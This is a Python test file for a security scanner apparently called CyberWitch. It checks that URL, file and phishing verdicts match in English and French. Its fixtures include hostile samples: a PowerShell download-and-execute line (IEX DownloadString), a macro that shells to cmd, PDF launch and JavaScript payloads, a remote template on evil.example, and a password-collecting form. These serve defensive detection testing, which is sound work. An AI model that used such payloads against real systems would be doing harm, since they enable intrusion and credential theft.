"""Every detector and scan, run in English AND French.

For each scenario we check, in both languages:
  * the expected verdict (dangerous / suspicious / clean / unknown);
  * that verdict and score are identical in both languages (translation must never
    change detection);
  * that every finding and check shown to the user is in the selected language
    (no French text left in English mode).
Includes real file scans with Microsoft Defender and the downloads guardian.
"""
from __future__ import annotations

import io
import re
import os
import shutil
import tempfile
import time
import unittest
import zipfile
import zlib
from email.message import EmailMessage
from pathlib import Path

_HOME = tempfile.mkdtemp(prefix="cw-lang-home-")
os.environ["CYBERWITCH_HOME"] = _HOME
os.environ["CYBERWITCH_PORT"] = "0"

from qt_app import get_app  # noqa: E402


from cyberwitch import i18n  # noqa: E402
from cyberwitch.engines import breach  # noqa: E402
from cyberwitch.engines.file_scanner import _EICAR, FileScanner  # noqa: E402
from cyberwitch.engines.phishing import (  # noqa: E402
    SAMPLE_PHISHING_EN, SAMPLE_PHISHING_FR, PhishingAnalyzer, category_label,
)
from cyberwitch.engines.url_scanner import UrlScanner  # noqa: E402
from cyberwitch.locales import en  # noqa: E402

APP = get_app()
LANGS = ("en", "fr")
FRENCH_SOURCE = set(en.MESSAGES)                      # French source strings
SAME_IN_BOTH = {k for k, v in en.MESSAGES.items() if k == v}


def strip_quotes(text: str) -> str:
    """Remove quoted user content (shown verbatim on purpose) before checking the language."""
    return re.sub(r"[“«][^”»]*[”»]", "", text)


def zip_bytes(files: dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        for name, data in files.items():
            z.writestr(name, data)
    return buf.getvalue()


def pdf(body: bytes) -> bytes:
    return b"%PDF-1.7\n1 0 obj\n<< " + body + b" >>\nendobj\ntrailer\n<< /Root 1 0 R >>\n%%EOF"


def compressed_pdf(body: bytes) -> bytes:
    payload = zlib.compress(body)
    return (b"%PDF-1.7\n1 0 obj\n<< /Length " + str(len(payload)).encode()
            + b" /Filter /FlateDecode >>\nstream\n" + payload + b"\nendstream\nendobj\n%%EOF")


URL_CASES = [  # (url, expected verdict)
    ("https://www.wikipedia.org/", "clean"),
    ("https://www.paypal.com/signin", "clean"),
    ("https://github.com/python/cpython", "clean"),
    ("http://paypal.com.secure-login.verify-account.top/login", "dangerous"),
    ("https://paypa1.com/signin", "dangerous"),
    ("http://185.12.44.3/bank/login.php", "dangerous"),
    ("amazon-verify.web.app/login", "dangerous"),
    ("https://www.google.com@evil-site.example/", "suspicious"),
    ("https://xn--pypal-4ve.com/", "suspicious"),
    ("javascript:alert(1)", "suspicious"),
    ("localhost", "unknown"),
]

FILE_CASES = [  # (name, bytes, expected verdict)
    ("notes.txt", b"Python revision: lists and dictionaries.", "clean"),
    ("invoice.pdf", pdf(b"/Type /Catalog /AcroForm 2 0 R /URI (https://www.wikipedia.org)"),
     "clean"),
    ("eicar.com", _EICAR, "dangerous"),
    ("auto_js.pdf", pdf(b"/OpenAction << /S /JavaScript /JS (app.alert(1)) >>"), "suspicious"),
    ("launch.pdf", pdf(b"/OpenAction << /S /L#61unch /F (cmd.exe) >> /J#61vaScript"),
     "dangerous"),
    ("hidden.pdf", compressed_pdf(b"<< /OpenAction << /S /JavaScript /JS (x) >> /Launch >>"),
     "dangerous"),
    ("exploit.pdf", pdf(b"/OpenAction << /S /JavaScript /JS (util.printf('%45000f',0)) >>"),
     "dangerous"),
    ("phish_link.pdf", pdf(b"/URI (http://paypal.com.secure-login.verify-account.top/login)"),
     "suspicious"),
    ("invoice.pdf.exe", b"MZ" + b"\0" * 200, "dangerous"),
    ("photo.jpg", b"MZ" + b"\0" * 200, "dangerous"),
    ("invoice‮fdp.exe", b"hello", "dangerous"),
    ("photos.zip", zip_bytes({"IMG.jpg.exe": b"MZ" + b"\0" * 64}), "dangerous"),
    ("archive.zip", zip_bytes({"readme.txt": _EICAR}), "dangerous"),
    ("update.ps1", b"powershell -nop -w hidden -enc " + b"SQBFAFgA" * 10
     + b"\nIEX (New-Object Net.WebClient).DownloadString('http://x/a')", "dangerous"),
    ("invoice.docm", zip_bytes({"[Content_Types].xml": b"<Types/>",
                                "word/vbaProject.bin": b"\0\0Sub AutoOpen()\r\n Shell \"cmd\"\r\n"}),
     "dangerous"),
    ("cv.docx", zip_bytes({"[Content_Types].xml": b"<Types/>",
                           "word/_rels/settings.xml.rels":
                               b'<Relationships><Relationship Id="r1" Type="http://schemas.openxml'
                               b'formats.org/officeDocument/2006/relationships/attachedTemplate"'
                               b' Target="http://evil.example/t.dotm" TargetMode="External"/>'
                               b'</Relationships>'}), "suspicious"),
    ("login.html", b"<form action='https://collect.evil.top/p'><input type='password'></form>",
     "suspicious"),
    ("shortcut.lnk", b"L\x00\x00\x00\x01\x14\x02\x00" + "powershell -w hidden".encode("utf-16-le"),
     "dangerous"),
]


def eml_with_attachment() -> bytes:
    msg = EmailMessage()
    msg["From"] = "Netflix <billing@netflix-account.xyz>"
    msg["Subject"] = "Invoice"
    msg["Authentication-Results"] = "mx.example; spf=fail; dkim=fail; dmarc=fail"
    msg.set_content("Please see the attached invoice.")
    msg.add_attachment(b"MZ" + b"\0" * 100, maintype="application", subtype="octet-stream",
                       filename="invoice.pdf.exe")
    return msg.as_bytes()


MESSAGE_CASES = [  # (message, expected verdict)
    (SAMPLE_PHISHING_EN, "dangerous"),
    (SAMPLE_PHISHING_FR, "dangerous"),
    ("Hi! Shall we meet tomorrow at 2pm at the library to revise Python? Docs:"
     " https://docs.python.org/3/", "clean"),
    ("Salut ! On se retrouve demain à 14h à la bibliothèque ? https://docs.python.org/3/",
     "clean"),
    ("Colissimo: your parcel is blocked, pay the fees immediately:"
     " http://colissimo-suivi.info-livraison.top/pay", "dangerous"),
    (eml_with_attachment(), "dangerous"),
]


class DetectionInBothLanguages(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.urls = UrlScanner()
        cls.files = FileScanner(url_checker=lambda u: cls.urls.scan(u, online=False),
                                options=lambda: {"defender": False})
        cls.msgs = PhishingAnalyzer(url_checker=lambda u: cls.urls.scan(u, online=False),
                                    file_checker=cls.files.scan_bytes)

    @classmethod
    def tearDownClass(cls):
        i18n.set_language(i18n.DEFAULT_LANGUAGE)
        shutil.rmtree(_HOME, ignore_errors=True)

    # ------------------------------------------------------------ helpers
    def assert_language(self, res, lang: str, label: str) -> None:
        texts = [f.title for f in res.findings] + [strip_quotes(f.detail) for f in res.findings] \
            + [s.name for s in res.sources] + [s.detail for s in res.sources] + [res.label]
        texts = [t for t in texts if t.strip()]
        if lang == "en":
            leaked = [t for t in texts if t in FRENCH_SOURCE and t not in SAME_IN_BOTH]
            french_words = [t for t in texts if any(w in t for w in (
                "é", "è", "à ", "ê", " le ", " la ", " les ", " des ", " est ", " une "))
                and not t.startswith(("http", "«"))]
            self.assertEqual(leaked + french_words, [], f"{label}: French text in English mode")
        else:
            english = [t for t in texts if t in en.MESSAGES.values()
                       and t not in FRENCH_SOURCE and t not in SAME_IN_BOTH]
            self.assertEqual(english, [], f"{label}: English text in French mode")

    def run_both(self, label, fn, expected):
        results = {}
        for lang in LANGS:
            i18n.set_language(lang)
            self.urls.clear_cache()
            res = fn()
            self.assertEqual(res.verdict, expected,
                             f"[{lang}] {label}: {res.verdict} {[f.title for f in res.findings]}")
            self.assert_language(res, lang, f"[{lang}] {label}")
            results[lang] = res
        self.assertEqual((results["en"].verdict, results["en"].score),
                         (results["fr"].verdict, results["fr"].score),
                         f"{label}: detection differs between languages")
        self.assertEqual(len(results["en"].findings), len(results["fr"].findings), label)
        return results

    # -------------------------------------------------------------- tests
    def test_website_detector(self):
        for url, expected in URL_CASES:
            with self.subTest(url=url):
                self.run_both(url, lambda u=url: self.urls.scan(u, online=False, use_cache=False),
                              expected)

    def test_file_scanner(self):
        for name, data, expected in FILE_CASES:
            with self.subTest(file=name):
                self.run_both(name, lambda n=name, d=data: self.files.scan_bytes(d, n), expected)

    def test_phishing_detector(self):
        for i, (msg, expected) in enumerate(MESSAGE_CASES):
            with self.subTest(message=i):
                r = self.run_both(f"message {i}", lambda m=msg: self.msgs.analyse(m), expected)
                if expected == "dangerous" and i < 2:
                    for lang in LANGS:  # the 4 families of the brief are all reported
                        cats = r[lang].extra["categories"]
                        for key in ("links", "sender", "sensitive", "manipulation"):
                            self.assertTrue(cats[key], f"[{lang}] message {i}: {key}")
        i18n.set_language("en")
        self.assertEqual(category_label("links"), "Suspicious links")
        i18n.set_language("fr")
        self.assertEqual(category_label("links"), "Liens suspects")

    def test_breach_recommendations(self):
        found = [{"name": "LinkedIn", "classes": ["Email addresses", "Passwords",
                                                  "Phone numbers"]}]
        i18n.set_language("en")
        en_tips = breach.recommendations(found)
        self.assertTrue(en_tips[0].startswith("Change the password"))
        self.assertEqual(breach.translate_classes(["Passwords"]), ["Passwords"])
        i18n.set_language("fr")
        fr_tips = breach.recommendations(found)
        self.assertTrue(fr_tips[0].startswith("Changez dès maintenant"))
        self.assertEqual(breach.translate_classes(["Passwords"]), ["Mots de passe"])
        self.assertEqual(len(en_tips), len(fr_tips))


class RealScansInBothLanguages(unittest.TestCase):
    """End-to-end through the core: real files on disk, Microsoft Defender, guardian."""

    @classmethod
    def setUpClass(cls):
        from cyberwitch.core import Core

        cls.tmp = Path(tempfile.mkdtemp(prefix="cw-lang-"))
        cls.core = Core(db_path=cls.tmp / "t.db", start_services=False)
        cls.core.set_setting("feed_auto", False)
        cls.notes = []
        cls.core.notification_created.connect(cls.notes.append)

    @classmethod
    def tearDownClass(cls):
        cls.core.set_setting("watch_enabled", False)
        cls.core.shutdown()
        i18n.set_language(i18n.DEFAULT_LANGUAGE)
        shutil.rmtree(cls.tmp, ignore_errors=True)

    def test_scan_files_with_defender(self):
        from cyberwitch.engines.file_scanner import find_defender

        for lang in LANGS:
            self.core.set_setting("language", lang)
            with self.subTest(lang=lang):
                clean = self.tmp / f"notes_{lang}.txt"
                clean.write_text("hello", "utf-8")
                res, _scan_id = self.core.scan_file(clean, "manual", online=False)
                self.assertEqual(res.verdict, "clean")
                if find_defender():
                    src = [s for s in res.sources if s.name == "Microsoft Defender"][0]
                    self.assertEqual(src.status, "ok")
                    self.assertEqual(src.detail, "no threat found" if lang == "en"
                                     else "aucune menace trouvée")
                bad = self.tmp / f"facture_{lang}.pdf"
                bad.write_bytes(pdf(b"/OpenAction << /S /JavaScript /JS (x) >> /Launch"))
                res, scan_id = self.core.scan_file(bad, "manual", online=False)
                self.assertEqual(res.verdict, "dangerous")
                item = self.core.quarantine_scan(scan_id)
                self.assertFalse(bad.exists())
                self.assertEqual(self.notes[-1]["title"], "The threat has been defeated!")
                self.assertIn("quarantine" if lang == "en" else "quarantaine",
                              self.notes[-1]["message"])
                self.core.delete_quarantine(item)

    def test_extension_api_and_guardian(self):
        watched = self.tmp / "Downloads"
        watched.mkdir()
        self.core.set_setting("watch_folders", [str(watched)])
        self.core.set_setting("watch_enabled", True)
        for lang in LANGS:
            self.core.set_setting("language", lang)
            with self.subTest(lang=lang):
                data = self.core.api_check_url("http://185.12.44.3/bank/login.php")
                self.assertEqual((data["verdict"], data["lang"]), ("dangerous", lang))
                self.assertEqual(data["reasons"][0]["title"],
                                 "IP address instead of a domain name" if lang == "en"
                                 else "Adresse IP au lieu d'un nom de domaine")
                before = len(self.notes)
                f = watched / f"setup_{lang}.pdf.exe"
                f.write_bytes(b"MZ" + b"\0" * 300)
                end = time.time() + 90
                while time.time() < end and not any(
                        "setup_" + lang in n["message"] for n in self.notes[before:]):
                    APP.processEvents()
                    time.sleep(0.1)
                note = next(n for n in self.notes[before:] if "setup_" + lang in n["message"])
                self.assertEqual(note["level"], "danger")
                self.assertIn("malicious code" if lang == "en" else "code malveillant",
                              note["message"])
        self.core.set_setting("watch_enabled", False)


if __name__ == "__main__":
    unittest.main()
